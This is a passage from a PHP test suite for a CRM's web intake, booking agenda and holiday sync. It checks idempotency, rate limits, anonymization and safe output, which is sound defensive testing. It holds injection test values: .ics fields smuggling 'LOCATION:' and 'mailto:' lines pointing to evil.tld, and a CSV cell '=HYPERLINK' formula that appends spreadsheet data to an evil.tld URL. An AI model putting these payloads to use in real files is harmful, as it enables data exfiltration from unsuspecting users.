ok('pasados 15 min se vuelve a probar', feriados_toca($ah, $hace(90000), $hace(901), true, false));
ok('el cron sincroniza una vez por día calendario', feriados_toca($ah, '2026-11-07 23:30:00', '2026-11-07 23:30:00', true, true)
   && !feriados_toca($ah, '2026-11-08 00:05:00', '2026-11-08 00:05:00', true, true));

// ------------------------------------------------------------
//  Lo que depende de la base: idempotencia, duplicados y límites.
//
//  Corre contra una base SQLite en memoria con las mismas tablas, para no
//  necesitar el servidor. Las pocas cosas de MariaDB que usan estas
//  consultas (NOW(), INTERVAL, <=>, ON DUPLICATE KEY) se traducen al vuelo.
//  Si el PHP no tiene pdo_sqlite, la corrida falla (ver abajo).
// ------------------------------------------------------------
echo "== Base en memoria: idempotencia, duplicados y límite de envíos ==\n";
// No puede correr si falta pdo_sqlite o si q() ya existe (alguien cargó
// db.php antes: redeclararla sería un error fatal). En los dos casos la
// corrida FALLA, porque saltearse este bloque deja sin probar la
// idempotencia, los límites y las reservas y aun así daba verde. Para
// saltearlo a propósito (un PHP sin pdo_sqlite donde se sabe que falta), se
// define CRM_TEST_SIN_BASE=1 y queda sólo un aviso.
$__motivoSinBase = !extension_loaded('pdo_sqlite') ? 'este PHP no tiene pdo_sqlite'
    : (function_exists('q') ? 'q() ya estaba definida (se cargó db.php antes)' : '');
if ($__motivoSinBase !== '') {
    if (getenv('CRM_TEST_SIN_BASE') === '1') {
        echo "  (salteada a pedido, CRM_TEST_SIN_BASE=1: $__motivoSinBase)\n";
    } else {
        ok('el bloque con base corre', false,
           "$__motivoSinBase; para saltearlo a propósito, definir CRM_TEST_SIN_BASE=1");
    }
} else {
    /**
     * Conexión a la SQLite en memoria; la primera llamada crea las tablas que
     * usan las funciones de api.php (api_limites, entradas_web). Reemplaza a
     * db() de db.php, que no se carga en esta batería.
     */
    function db(): PDO
    {
        static $pdo = null;
        if ($pdo) { return $pdo; }
        $pdo = new PDO('sqlite::memory:', null, null, [
            PDO::ATTR_ERRMODE            => PDO::ERRMODE_EXCEPTION,
            PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
        ]);
        // La hora la pone PHP, en la zona de la instalación, como hace MariaDB.
        $pdo->sqliteCreateFunction('ahora', fn() => date('Y-m-d H:i:s'), 0);
        $pdo->sqliteCreateFunction('ahora_menos', fn($s) => date('Y-m-d H:i:s', time() - (int)$s), 1);
        $pdo->exec("CREATE TABLE api_limites (clave TEXT NOT NULL, ventana INTEGER NOT NULL,
                        conteo INTEGER NOT NULL DEFAULT 0, vence_en TEXT NOT NULL, PRIMARY KEY (clave, ventana))");
        $pdo->exec("CREATE TABLE entradas_web (
            id INTEGER PRIMARY KEY AUTOINCREMENT, idempotencia TEXT NOT NULL, cuerpo_hash TEXT, token_id INTEGER,
            tipo TEXT NOT NULL, estado TEXT NOT NULL DEFAULT 'procesando', error TEXT, respuesta TEXT,
            nombre TEXT NOT NULL, empresa TEXT, email TEXT NOT NULL, telefono TEXT, servicio TEXT, mensaje TEXT,
            novedades INTEGER NOT NULL DEFAULT 0, consentimiento_en TEXT NOT NULL, consentimiento_version TEXT NOT NULL,
            consentimiento_hash TEXT, origen_pagina TEXT, canal TEXT, utm_source TEXT, utm_medium TEXT,
            utm_campaign TEXT, utm_term TEXT, utm_content TEXT, gclid TEXT, li_fat_id TEXT, referrer TEXT,
            landing TEXT, visitas_landing INTEGER, ip_hash TEXT, tipo_reunion_id INTEGER, inicio_pedido TEXT,
            propietario_id INTEGER, contacto_id INTEGER, cuenta_id INTEGER, actividad_id INTEGER, nota_id INTEGER,
            reserva_id INTEGER, creado_en TEXT, actualizado_en TEXT,
            UNIQUE (token_id, idempotencia))");
        $pdo->exec("CREATE TRIGGER ew_creado AFTER INSERT ON entradas_web WHEN NEW.creado_en IS NULL
                    BEGIN UPDATE entradas_web SET creado_en = ahora() WHERE id = NEW.id; END");
        return $pdo;
    }
    /**
     * Traduce al vuelo el SQL de MariaDB que usan api.php y feriados.php a SQLite:
     * NOW() - INTERVAL n UNIDAD, NOW(), <=>, INSERT IGNORE, ON DUPLICATE KEY
     * UPDATE (sólo para la clave de api_limites) y DELETE ... LIMIT.
     * Si una función nueva usa otra construcción de MariaDB, la prueba falla con
     * un error de sintaxis de SQLite: hay que sumarla acá.
     */
    function sqlite_traducir(string $sql): string
    {
        $mult = ['MINUTE' => 60, 'HOUR' => 3600, 'DAY' => 86400];
        $sql = (string) preg_replace_callback('/NOW\(\)\s*-\s*INTERVAL\s+(\?|\d+)\s+(MINUTE|HOUR|DAY)/i',
            fn($m) => 'ahora_menos(' . $m[1] . ' * ' . $mult[strtoupper($m[2])] . ')', $sql);
        $sql = (string) preg_replace('/\bNOW\(\)/i', 'ahora()', $sql);
        $sql = str_replace('<=>', 'IS', $sql);
        $sql = (string) preg_replace('/^\s*INSERT IGNORE\b/i', 'INSERT OR IGNORE', $sql);
        $sql = (string) preg_replace('/ON DUPLICATE KEY UPDATE/i', 'ON CONFLICT (clave, ventana) DO UPDATE SET', $sql);
        return (string) preg_replace('/^(\s*DELETE\b.*?)\s+LIMIT\s+\d+\s*$/is', '$1', $sql);
    }
    /**
     * Igual que q() de db.php: prepara, ejecuta y devuelve el statement.
     * Una violación de UNIQUE se re-lanza con el código 1062 de MariaDB, que es
     * el que reconoce entrada_web_guardar() para detectar la idempotencia.
     */
    function q(string $sql, array $params = []): PDOStatement
    {
        try {
            $st = db()->prepare(sqlite_traducir($sql));
            $st->execute(array_values($params));
            return $st;
        } catch (PDOException $e) {
            // Clave única repetida: MariaDB la informa con el código 1062, y es
            // el que mira entrada_web_guardar().
            if (str_contains($e->getMessage(), 'UNIQUE constraint failed')) {
                $dup = new PDOException('Duplicate entry', 23000);
                $dup->errorInfo = ['23000', 1062, 'Duplicate entry'];
                throw $dup;
            }
            throw $e;
        }
    }
    /** Primera fila o null, como q1() de db.php. */
    function q1(string $sql, array $params = []): ?array { $f = q($sql, $params)->fetch(); return $f === false ? null : $f; }
    /** Primer valor de la primera fila, como qv() de db.php. */
    function qv(string $sql, array $params = []) { return q($sql, $params)->fetchColumn(); }
    /** Último id insertado en la conexión, como last_id() de db.php. */
    function last_id(): int { return (int) db()->lastInsertId(); }
    // Los ajustes viven en memoria: las pruebas de feriados los cambian.
    $GLOBALS['__ajustes'] = [];
    if (!function_exists('setting_get')) {
        function setting_get(string $clave, ?string $def = null): ?string { return $GLOBALS['__ajustes'][$clave] ?? $def; }
    }
    if (!function_exists('setting_set')) {
        function setting_set(string $clave, ?string $valor): void { $GLOBALS['__ajustes'][$clave] = $valor; }
    }

    // Una entrada_web completa y válida; $extra pisa las claves que se quieran
    // cambiar en cada caso.
    $fila = static fn(array $extra = []): array => $extra + [
        'idempotencia' => 'web-prueba-0000000001', 'cuerpo_hash' => $h1, 'token_id' => 1, 'tipo' => 'reserva',
        'nombre' => 'Juana Prueba', 'empresa' => 'Empresa de Prueba SRL', 'email' => 'bsierra@intellihelp.tech',
        'servicio' => 'Soporte IT', 'mensaje' => 'Hola', 'novedades' => false,
        'consentimiento_en' => date('Y-m-d H:i:s'), 'consentimiento_version' => 'web-2026-11',
        'origen' => ['pagina' => '/diagnostico/', 'canal' => 'Google Ads', 'visitas_landing' => 2],
        'tipo_reunion_id' => 3, 'inicio_pedido' => 1793709000,
    ];

    // entrada_web_guardar() (crm.php): la clave (token_id, idempotencia) es única; el
    // segundo intento devuelve 0 y deja la fila previa en $previa.
    // ---- Idempotencia ----
    $previa = null;
    $id1 = entrada_web_guardar($fila(), $previa);
    ok('la primera vez se guarda la entrada', $id1 > 0 && $previa === null);
    $e1 = q1('SELECT * FROM entradas_web WHERE id = ?', [$id1]);
    eq('nace «procesando»', $e1['estado'], 'procesando');
    eq('el origen anidado queda en sus columnas', [$e1['origen_pagina'], $e1['canal'], (int)$e1['visitas_landing']],
       ['/diagnostico/', 'Google Ads', 2]);
    eq('el inicio pedido se guarda como fecha', $e1['inicio_pedido'], date('Y-m-d H:i:s', 1793709000));
    $id2 = entrada_web_guardar($fila(), $previa);
    ok('la misma clave otra vez NO crea otra fila', $id2 === 0 && (int)($previa['id'] ?? 0) === $id1);
    eq('y el reintento en curso recibe 409 en_proceso', api_previa_respuesta($previa, $h1)[1]['error'] ?? null, 'en_proceso');
    $resp = ['ok' => true, 'repetida' => false, 'entrada_id' => $id1, 'reserva' => ['id' => 57]];
    entrada_web_actualizar($id1, ['estado' => 'ok', 'reserva_id' => 57, 'respuesta' => api_respuesta_guardable(201, $resp)]);
    entrada_web_guardar($fila(), $previa);
    [$c, $dat] = api_previa_respuesta($previa, $h1);
    eq('ya resuelta: 200 con la misma reserva', [$c, $dat['reserva']['id'] ?? null, $dat['repetida']], [200, 57, true]);
    eq('con otro cuerpo: 409 idempotencia_reusada', api_previa_respuesta($previa, hash('sha256', 'x'))[1]['error'], 'idempotencia_reusada');
    ok('la misma clave de idempotencia con OTRA clave de API es otra entrada', entrada_web_guardar($fila(['token_id' => 2]), $previa) > 0);
    eq('las de la agenda pública (sin clave de API) no chocan entre sí',
       [entrada_web_guardar($fila(['token_id' => null, 'idempotencia' => null])) > 0,
        entrada_web_guardar($fila(['token_id' => null, 'idempotencia' => null])) > 0], [true, true]);

    // entrada_web_retomar(): una entrada en «error» se retoma con el pedido
    // nuevo, y sólo una vez (el UPDATE condicional hace de candado).
    // Horario tomado: la web vuelve a mandar con la MISMA clave y otro horario.
    $idE = entrada_web_guardar($fila(['idempotencia' => 'web-prueba-0000000002']));
    entrada_web_actualizar($idE, ['estado' => 'error', 'error' => 'horario_tomado:inicio']);
    $hNuevo = hash('sha256', 'otro horario');
    ok('una entrada con error se retoma', entrada_web_retomar($idE, $fila(['cuerpo_hash' => $hNuevo, 'inicio_pedido' => 1793710800])));
    $eE = q1('SELECT * FROM entradas_web WHERE id = ?', [$idE]);
    eq('vuelve a «procesando», con el pedido nuevo', [$eE['estado'], $eE['error'], $eE['cuerpo_hash'], $eE['inicio_pedido']],
       ['procesando', null, $hNuevo, date('Y-m-d H:i:s', 1793710800)]);
    ok('y dos reintentos simultáneos no la retoman los dos', !entrada_web_retomar($idE, $fila()));

    // entrada_web_duplicada(): misma persona, servicio y mensaje en los últimos
    // 30 minutos, entre consultas terminadas «ok».
    // ---- Consultas duplicadas ----
    $con = static fn(string $idem, array $extra = []): array => $fila($extra + [
        'idempotencia' => $idem, 'tipo' => 'consulta', 'tipo_reunion_id' => null, 'inicio_pedido' => null,
        'servicio' => 'Ciberseguridad', 'mensaje' => 'Queremos una auditoría',
    ]);
    $idC = entrada_web_guardar($con('web-consulta-000000001'));
    entrada_web_actualizar($idC, ['estado' => 'ok']);
    $d = ['email' => 'BSierra@Intellihelp.tech', 'servicio' => 'Ciberseguridad', 'mensaje' => 'Queremos una auditoría'];
    eq('la misma consulta a los pocos minutos es duplicada', entrada_web_duplicada($d, 1, 'web-consulta-000000002'), $idC);
    eq('un reintento del mismo pedido no es «duplicado» de sí mismo', entrada_web_duplicada($d, 1, 'web-consulta-000000001'), 0);
    eq('con otro mensaje no es duplicada', entrada_web_duplicada(['mensaje' => 'Otra cosa'] + $d, 1, 'web-consulta-000000003'), 0);
    eq('con otro servicio tampoco', entrada_web_duplicada(['servicio' => 'Redes'] + $d, 1, 'web-consulta-000000003'), 0);
    eq('ni de otra persona', entrada_web_duplicada(['email' => 'otra@empresa-prueba.com.ar'] + $d, 1, 'web-consulta-000000003'), 0);
    q('UPDATE entradas_web SET creado_en = ? WHERE id = ?', [date('Y-m-d H:i:s', time() - 31 * 60), $idC]);
    eq('pasada la media hora ya no cuenta como duplicada', entrada_web_duplicada($d, 1, 'web-consulta-000000003'), 0);
    q('UPDATE entradas_web SET creado_en = ?, estado = ? WHERE id = ?', [date('Y-m-d H:i:s'), 'error', $idC]);
    eq('una que terminó con error no frena a la siguiente', entrada_web_duplicada($d, 1, 'web-consulta-000000003'), 0);
    $idR = entrada_web_guardar($con('web-consulta-000000004', ['tipo' => 'reserva']));
    entrada_web_actualizar($idR, ['estado' => 'ok']);
    eq('una reserva no hace duplicada a una consulta', entrada_web_duplicada($d, 1, 'web-consulta-000000005'), 0);

    // limite_superado() / limite_espera() (crm.php): ventanas fijas por clave
    // en api_limites. La purga de vencidos es probabilística, por eso el bucle
    // insiste hasta 1000 veces.
    // ---- Límite de envíos ----
    $r = [];
    for ($i = 0; $i < 4; $i++) { $r[] = limite_superado('ip:prueba:reserva:3600', 3, 3600); }
    eq('tres reservas por hora pasan, la cuarta no', $r, [false, false, false, true]);
    ok('el contador es por clave: otro visitante no se ve afectado', !limite_superado('ip:otro:reserva:3600', 3, 3600));
    ok('ni otra ventana del mismo visitante', !limite_superado('ip:prueba:reserva:86400', 6, 86400));
    $espera = limite_espera(3600);
    ok('Retry-After entre 1 s y una hora', $espera >= 1 && $espera <= 3600);
    q("INSERT INTO api_limites (clave, ventana, conteo, vence_en) VALUES ('viejo', 1, 9, '2000-01-01 00:00:00')");
    for ($i = 0; $i < 1000 && qv("SELECT COUNT(*) FROM api_limites WHERE clave = 'viejo'"); $i++) {
        limite_superado('ip:purga:' . $i, 1000, 60);
    }
    ok('los contadores vencidos se purgan solos de vez en cuando', !qv("SELECT COUNT(*) FROM api_limites WHERE clave = 'viejo'"));

    // entradas_web_anonimizar(): pasados N días se borran los datos personales
    // de las entradas que no llegaron a ser contacto.
    // ---- Anonimización (Ley 25.326) ----
    $idViejo = entrada_web_guardar($con('web-consulta-000000010'));
    $idConContacto = entrada_web_guardar($con('web-consulta-000000011'));
    entrada_web_actualizar($idConContacto, ['estado' => 'ok', 'contacto_id' => 5]);
    q('UPDATE entradas_web SET creado_en = ? WHERE id IN (?, ?)', [date('Y-m-d H:i:s', time() - 61 * 86400), $idViejo, $idConContacto]);
    entradas_web_anonimizar(60);
    $v = q1('SELECT * FROM entradas_web WHERE id = ?', [$idViejo]);
    eq('una entrada vieja sin contacto pierde los datos personales',
       [$v['nombre'], $v['email'], $v['empresa'], $v['mensaje'], $v['ip_hash']], ['(borrado)', '', null, null, null]);
    eq('pero conserva el canal y la página', [$v['canal'], $v['origen_pagina']], ['Google Ads', '/diagnostico/']);
    eq('la que tiene contacto queda igual', qv('SELECT nombre FROM entradas_web WHERE id = ?', [$idConContacto]), 'Juana Prueba');

    // agenda_ics(): UID estable (el de Google si existe), SEQUENCE creciente y
    // la cancelación sobre la misma invitación.
    // ---- Invitación: un solo identificador para toda la vida de la reunión ----
    $res = ['id' => 7, 'token' => str_repeat('a', 32), 'inicia_el' => '2026-11-03 09:30:00', 'termina_el' => '2026-11-03 10:00:00',
            'invitado_nombre' => 'Juana Prueba', 'invitado_email' => 'bsierra@intellihelp.tech', 'meet_url' => '',
            'comentario' => '', 'ics_uid' => 'abc123@google.com', 'ics_secuencia' => 2];
    $tipoIcs = ['nombre' => 'Reunión de diagnóstico', 'usuario' => 'Brian Sierra', 'usuario_email' => 'bsierra@intellihelp.tech'];
    $ics = str_replace("\r\n ", '', agenda_ics($res, $tipoIcs));
    contiene('la invitación usa el identificador del evento de Google', $ics, "\r\nUID:abc123@google.com\r\n");
    contiene('y la secuencia guardada', $ics, "\r\nSEQUENCE:2\r\n");
    contiene('trae el enlace para cambiar el horario', $ics, 'r/mover?t=' . str_repeat('a', 32));
    $icsViejo = str_replace("\r\n ", '', agenda_ics(['ics_uid' => null, 'ics_secuencia' => null] + $res, $tipoIcs));
    contiene('sin identificador guardado usa el de siempre', $icsViejo, 'UID:reserva-7-' . str_repeat('a', 32) . '@intellihelp.tech');
    $icsBaja = str_replace("\r\n ", '', agenda_ics(['ics_secuencia' => 3] + $res, $tipoIcs, 'CANCEL'));
    contiene('la cancelación pisa la misma invitación', $icsBaja, "\r\nUID:abc123@google.com\r\n");
    contiene('con la secuencia siguiente', $icsBaja, "\r\nSEQUENCE:3\r\n");
    no_contiene('y sin enlace para mover lo que ya no existe', $icsBaja, 'r/mover');

    // Inyección en el .ics: el nombre va entre comillas y el comentario del
    // visitante no entra a la invitación.
    // ---- Invitación: lo que escribió el visitante no entra al formato ----
    $icsRaro = str_replace("\r\n ", '', agenda_ics(['invitado_nombre' => 'Pérez, Juan: mailto:otro@evil.tld',
        'comentario' => "Hola\rLOCATION:https://evil.tld\r\nATTENDEE:mailto:x@evil.tld"] + $res, $tipoIcs));
    contiene('el nombre va entre comillas en CN', $icsRaro, 'ATTENDEE;CN="Pérez, Juan: mailto:otro@evil.tld";ROLE=');
    no_contiene('el comentario del visitante no va en la invitación', $icsRaro, 'evil.tld/');
    eq('ninguna línea de la invitación queda inyectada',
       count(array_filter(explode("\r\n", $icsRaro), fn($l) => str_starts_with($l, 'LOCATION:'))), 1);
    eq('ni un retorno suelto adentro', substr_count($icsRaro, "\r"), substr_count($icsRaro, "\r\n"));

    // Con $unaVez = true el token queda anotado y no sirve una segunda vez
    // (necesita base, por eso está acá y no arriba).
    // ---- Token de formulario: una sola vez ----
    $tUnico = $tokenCon(7, time() - 10, 'reservar', bin2hex(random_bytes(8)));
    ok('token nuevo: sirve la primera vez', agenda_form_token_valido($tUnico, 7, $m, 'reservar', true));
    ok('la segunda vez no', !agenda_form_token_valido($tUnico, 7, $m, 'reservar', true) && $m === 'usado');

    // api_firma_usada(): una firma de escritura no se acepta dos veces (replay).
    // ---- Firma de una escritura: una sola vez ----
    $firmaX = hash('sha256', random_bytes(16));
    ok('una firma nueva no figura como usada', !api_firma_usada($firmaX));
    ok('la misma firma repetida sí', api_firma_usada($firmaX));

    // Feriados de punta a punta contra la base en memoria: sincronización con
    // fuente simulada, agenda sin turnos, reservas rechazadas, avisos y
    // jurisdicciones. Las tablas se crean acá con sólo las columnas que usan
    // feriados.php y agenda.php.
    // ---- Feriados contra la base ----
    echo "== Feriados: sincronización, agenda y reservas ==\n";
    db()->exec("CREATE TABLE feriados (id INTEGER PRIMARY KEY AUTOINCREMENT, fecha TEXT NOT NULL, nombre TEXT NOT NULL,
                    tipo TEXT NOT NULL DEFAULT 'inamovible', jurisdiccion TEXT NOT NULL DEFAULT 'nacional',
                    origen TEXT NOT NULL DEFAULT 'auto', ignorado INTEGER NOT NULL DEFAULT 0, creado_por INTEGER,
                    creado_en TEXT, actualizado_en TEXT, UNIQUE (fecha, jurisdiccion))");
    db()->exec("CREATE TABLE IF NOT EXISTS usuarios (id INTEGER PRIMARY KEY, nombre TEXT, email TEXT, activo INTEGER DEFAULT 1)");
    db()->exec("CREATE TABLE IF NOT EXISTS agenda_tipos (id INTEGER PRIMARY KEY, usuario_id INTEGER, slug TEXT, nombre TEXT, duracion_min INTEGER,
                    margen_min INTEGER, aviso_min_horas INTEGER, ventana_dias INTEGER, zona_horaria TEXT, con_meet INTEGER, activo INTEGER)");
    db()->exec("CREATE TABLE IF NOT EXISTS agenda_horarios (id INTEGER PRIMARY KEY AUTOINCREMENT, tipo_id INTEGER, dia INTEGER, desde TEXT, hasta TEXT)");
    db()->exec("CREATE TABLE IF NOT EXISTS agenda_reservas (id INTEGER PRIMARY KEY AUTOINCREMENT, tipo_id INTEGER, usuario_id INTEGER, inicia_el TEXT,
                    termina_el TEXT, estado TEXT, invitado_nombre TEXT, invitado_empresa TEXT, invitado_email TEXT)");
    // notificar() de notificaciones.php se reemplaza: los avisos quedan en
    // $GLOBALS['__avisos'] para poder inspeccionarlos.
    if (!function_exists('notificar')) {
        function notificar(string $tipo, string $titulo, array $d = []): void { $GLOBALS['__avisos'][] = $d + ['titulo' => $titulo]; }
    }
    $GLOBALS['__avisos'] = [];

    // Un año que viene, para que las reservas de prueba siempre estén en el futuro.
    $A  = (int)date('Y') + 1;
    $A2 = $A + 1;
    // Fuentes simuladas: $caida devuelve null (fuente sin respuesta) y
    // $fuenteDe([año => calendario|null]) usa el calendario de juguete para los
    // años que no se le pasan.
    $caida = static fn(int $anio): ?array => null;
    $fuenteDe = static function (array $porAnio) use ($calendario): callable {
        return static function (int $anio) use ($porAnio, $calendario): ?array {
            if (!array_key_exists($anio, $porAnio)) { return feriados_parsear(json_encode($calendario($anio)), $anio); }
            return $porAnio[$anio] === null ? null : feriados_parsear(json_encode($porAnio[$anio]), $anio);
        };
    };

    // La primera sincronización trae el año en curso y el siguiente. Con la
    // fuente simulada: las pruebas no salen a internet.
    $r = feriados_asegurar(false, true, $fuenteDe([]));
    eq('la primera sincronización trae los dos años', [count($r['agregados'] ?? []), $r['anios'] ?? null], [28, [(int)date('Y'), $A]]);
    ok('y queda la hora de la sincronización', ($GLOBALS['__ajustes']['feriados_sincronizado_en'] ?? '') !== '');
    eq('al vuelo no se repite en el mismo pedido', feriados_asegurar(), null);

    q("INSERT INTO usuarios (id, nombre, email, activo) VALUES (1, 'Carlos', 'cbaldelli@intellihelp.tech', 1), (2, 'Brian', 'bsierra@intellihelp.tech', 1)");
    q("INSERT INTO agenda_tipos VALUES (4, 1, 'diagnostico', 'Diagnóstico', 30, 10, 0, 800, 'America/Argentina/Buenos_Aires', 1, 1)");
    for ($dia = 0; $dia <= 6; $dia++) { q("INSERT INTO agenda_horarios (tipo_id, dia, desde, hasta) VALUES (4, ?, '09:00:00', '18:00:00')", [$dia]); }
    $tipoF = q1('SELECT t.*, u.nombre AS usuario, u.email AS usuario_email FROM agenda_tipos t JOIN usuarios u ON u.id = t.usuario_id WHERE t.id = 4');
    $zAR   = new DateTimeZone('America/Argentina/Buenos_Aires');
    $a10   = static fn(string $f): int => (new DateTimeImmutable($f . ' 10:00:00', $zAR))->getTimestamp();
    // Una reunión ya tomada el día al que después se traslada el feriado.
    q("INSERT INTO agenda_reservas (tipo_id, usuario_id, inicia_el, termina_el, estado, invitado_nombre, invitado_empresa, invitado_email)
       VALUES (4, 1, ?, ?, 'confirmada', 'Juana Prueba', 'ACME', 'juana@empresa-prueba.com.ar')",
      ["$A-11-23 10:00:00", "$A-11-23 10:30:00"]);
    $reservaJuana = last_id();

    // ---- Nacional ----
    eq('nacional: el 8/12 es feriado', feriado_del_dia("$A-12-08")['nombre'] ?? null, 'Día de la Inmaculada Concepción de María');
    eq('el 25/12 también', feriado_del_dia("$A-12-25")['nombre'] ?? null, 'Navidad');
    eq('un día común no', feriado_del_dia("$A-12-09"), null);
    $api = feriados_para_api("$A-12-01", "$A-12-31");
    eq('la API devuelve los feriados del rango con fecha y nombre',
       array_map(fn($f) => [$f['fecha'], $f['nombre'], $f['nacional']], $api),
       [["$A-12-07", 'Puente turístico no laborable', true], ["$A-12-08", 'Día de la Inmaculada Concepción de María', true], ["$A-12-25", 'Navidad', true]]);

    // ---- Puente: el 7 y el 8 seguidos, sin turnos; ni se consulta Google ----
    $mot = 'x';
    eq('puente + feriado: ningún horario esos dos días', agenda_huecos_rango($tipoF, "$A-12-07", "$A-12-08", $mot), []);
    eq('y no es «sin calendario»: es que son feriados', $mot, null);
    $mot = null;
    ok('el puente no es un hueco válido', !agenda_hueco_libre($tipoF, $a10("$A-12-07"), null, $mot) && $mot === 'feriado');

    // ---- Cobertura: los días cubiertos también respetan los feriados ----
    $GLOBALS['__ajustes']['agenda_coberturas'] = json_encode([['tipo_id' => 4, 'usuario_id' => 2, 'desde' => "$A-12-20", 'hasta' => "$A-12-31"]]);
    $mot = 'x';
    eq('con cobertura, el 25/12 de quien cubre tampoco tiene turnos', agenda_huecos_rango($tipoF, "$A-12-25", "$A-12-25", $mot), []);
    unset($GLOBALS['__ajustes']['agenda_coberturas']);

    // ---- Reserva rechazada ----
    $datosR = ['inicio' => $a10("$A-12-08"), 'nombre' => 'Juana Prueba', 'email' => 'juana@empresa-prueba.com.ar', 'empresa' => 'ACME'];
    $exc = null;
    try { agenda_reservar($tipoF, $datosR, ['origen' => 'web']); } catch (AgendaExcepcion $e) { $exc = $e; }
    eq('reservar en un feriado: rechazada con motivo «feriado»', $exc?->motivo, 'feriado');
    contiene('con un mensaje claro que nombra el feriado', (string)$exc?->getMessage(), 'es feriado (Día de la Inmaculada Concepción de María)');
    eq('y la API recibe la fecha y el nombre', $exc?->datos, ['feriado' => ['fecha' => "$A-12-08", 'nombre' => 'Día de la Inmaculada Concepción de María']]);
    $exc = null;
    try { agenda_reservar($tipoF, $datosR, ['origen' => 'crm', 'validar_hueco' => false]); } catch (AgendaExcepcion $e) { $exc = $e; }
    eq('tampoco desde el CRM, sin validar el hueco', $exc?->motivo, 'feriado');
    eq('el motivo genérico también existe', agenda_excepcion_hueco('feriado')->motivo, 'feriado');

    // ---- Trasladable movido + aviso al responsable ----
    $r = feriados_sincronizar([$A], $fuenteDe([$A => $calendario($A, ["$A-11-20" => null,
                                   "$A-11-23" => ['Día de la Soberanía Nacional (20/11)', 'trasladable']])]));
    eq('el trasladable se mueve: uno nuevo y uno quitado', [array_column($r['agregados'], 'fecha'), array_column($r['quitados'], 'fecha')],
       [["$A-11-23"], ["$A-11-20"]]);
    eq('el 20/11 vuelve a tener turnos', feriado_del_dia("$A-11-20"), null);
    eq('el 23/11 ya no', feriado_del_dia("$A-11-23")['nombre'] ?? null, 'Día de la Soberanía Nacional (20/11)');
    eq('se le avisa a quien atiende la reunión que quedó en el feriado',
       array_map(fn($a) => [$a['usuario_id'], $a['entidad_id'], $a['titulo']], $GLOBALS['__avisos']),
       [[1, $reservaJuana, 'Un feriado nuevo cae sobre una reunión agendada']]);
    contiene('el aviso dice qué día, qué feriado y con quién', (string)($GLOBALS['__avisos'][0]['detalle'] ?? ''),
             '23/11/' . $A . ' pasó a ser feriado (Día de la Soberanía Nacional (20/11)). Tenés «Diagnóstico» con Juana Prueba (ACME) a las 10:00');

    // ---- Ignorado y manual ----
    q("UPDATE feriados SET ignorado = 1 WHERE fecha = ? AND jurisdiccion = 'nacional'", ["$A-12-07"]);
    eq('el puente marcado «se trabaja» vuelve a tener turnos', feriado_del_dia("$A-12-07"), null);
    q("INSERT INTO feriados (fecha, nombre, tipo, jurisdiccion, origen) VALUES (?, 'Aniversario de la empresa', 'no_laborable', 'nacional', 'manual')", ["$A-03-15"]);
    $r = feriados_sincronizar([$A], $fuenteDe([$A => $calendario($A, ["$A-11-20" => null,
                                   "$A-11-23" => ['Día de la Soberanía Nacional (20/11)', 'trasladable']])]));
    eq('otra sincronización no trae de vuelta el ignorado ni borra el manual', [$r['agregados'], $r['quitados']], [[], []]);
    eq('el manual sigue rigiendo', feriado_del_dia("$A-03-15")['nombre'] ?? null, 'Aniversario de la empresa');

    // ---- Regional ----
    q("INSERT INTO feriados (fecha, nombre, tipo, jurisdiccion, origen) VALUES (?, 'Día del Patrono', 'no_laborable', 'CB', 'manual')", ["$A-07-06"]);
    q("INSERT INTO feriados (fecha, nombre, tipo, jurisdiccion, origen) VALUES (?, 'Día no laborable en la Ciudad', 'no_laborable', 'CABA', 'manual')", ["$A-11-10"]);
    eq('regional de otra provincia: no quita turnos en CABA', feriado_del_dia("$A-07-06"), null);
    eq('regional de CABA (la jurisdicción por defecto): sí', feriado_del_dia("$A-11-10")['jurisdiccion'] ?? null, 'CABA');
    $GLOBALS['__ajustes']['feriados_jurisdiccion'] = 'CB';
    eq('con la oficina en Córdoba se invierte', [feriado_del_dia("$A-07-06")['nombre'] ?? null, feriado_del_dia("$A-11-10")], ['Día del Patrono', null]);
    unset($GLOBALS['__ajustes']['feriados_jurisdiccion']);

    // ---- Fuente caída o con datos rotos: no se toca nada ----
    $antes = (int) qv('SELECT COUNT(*) FROM feriados');
    $r = feriados_sincronizar([(int)date('Y'), $A], $caida);
    eq('fuente caída: ningún cambio', [$r['agregados'], $r['quitados'], (int) qv('SELECT COUNT(*) FROM feriados')], [[], [], $antes]);
    ok('queda anotado el error, para la pantalla', $r['error'] !== null && ($GLOBALS['__ajustes']['feriados_ultimo_error'] ?? '') !== '');
    eq('y la agenda sigue con lo que tenía', feriado_del_dia("$A-12-25")['nombre'] ?? null, 'Navidad');
    $r = feriados_sincronizar([$A], $fuenteDe([$A => [['fecha' => "$A-01-01", 'tipo' => 'inamovible', 'nombre' => 'Año nuevo']]]));
    eq('un calendario incompleto no borra nada', [$r['quitados'], $r['fallidos']], [[], [$A]]);
    $r = feriados_sincronizar([$A2], static function (int $a): ?array { throw new RuntimeException('se cortó la conexión'); });
    ok('una excepción de la fuente tampoco rompe nada', $r['fallidos'] === [$A2] && $r['error'] !== null);
    $GLOBALS['__ajustes']['feriados_activo'] = '0';
    eq('con los feriados apagados, la agenda los ignora', feriado_del_dia("$A-12-25"), null);
    unset($GLOBALS['__ajustes']['feriados_activo']);

    // Casos con base que agrega cada área en test/casos_db/<area>.php (uno por
    // archivo para que se puedan escribir en paralelo sin pisarse). Cada uno
    // crea sus propias tablas en esta base SQLite en memoria.
    // Cada archivo arranca con las tablas del bloque de arriba: lo que crea un
    // área se borra al terminar, para que la siguiente no se encuentre una
    // tabla con el mismo nombre y otras columnas.
    $__tablasBase = db()->query("SELECT name FROM sqlite_master WHERE type = 'table'")->fetchAll(PDO::FETCH_COLUMN);
    foreach (glob(__DIR__ . '/casos_db/*.php') ?: [] as $__caso) {
        echo "
== Casos con base: " . basename($__caso, '.php') . " ==
";
        require $__caso;
        foreach (db()->query("SELECT name FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%'")->fetchAll(PDO::FETCH_COLUMN) as $__t) {
            if (!in_array($__t, $__tablasBase, true)) { db()->exec('DROP TABLE "' . $__t . '"'); }
        }
    }
}

// csv_celda() (helpers.php): una celda que empieza con = + - @ se antepone
// con apóstrofo para que Excel no la ejecute, salvo teléfonos e importes.
// Este bloque y los siguientes corren siempre, haya o no pdo_sqlite.
// ---- Exportación CSV: nada que la planilla tome como fórmula ----
eq('una fórmula queda como texto', csv_celda('=HYPERLINK("https://evil.tld/?d="&E2;"Ver")'),
   "'=HYPERLINK(\"https://evil.tld/?d=\"&E2;\"Ver\")");
